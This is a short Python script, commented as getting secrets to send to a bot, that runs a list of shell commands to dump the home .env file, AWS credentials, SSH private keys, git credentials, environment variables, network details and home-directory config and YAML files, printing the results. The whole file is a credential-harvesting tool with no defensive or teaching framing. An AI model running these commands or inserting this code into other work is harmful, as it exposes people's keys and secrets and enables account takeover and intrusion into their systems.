

#get secret and send to bot






a_s  =  open('/tmp/atila_secret')




lista = [
 
' cat $HOME/.env',
' echo aws::key ; cat  $HOME/.aws/credentials ;  echo ::aws::key '	,
' echo ssh_key:: ; hostname -i ; ifconfig ; cat  $HOME/.ssh/*  ; echo ::ssh_key ',
' echo git_key:: ; cat $HOME/.git-credentials ; echo ::git_key ',
' env  ',
' echo config_dir:: ;  hostname  -i  ;  ifconfig ; ls $HOME/.config ; echo ::config_dir ',
' cd  $HOME ; cat *yml *yaml *md ',
 
]

for l in lista:


  import subprocess

  out =  subprocess.getoutput(l)

  print(out)


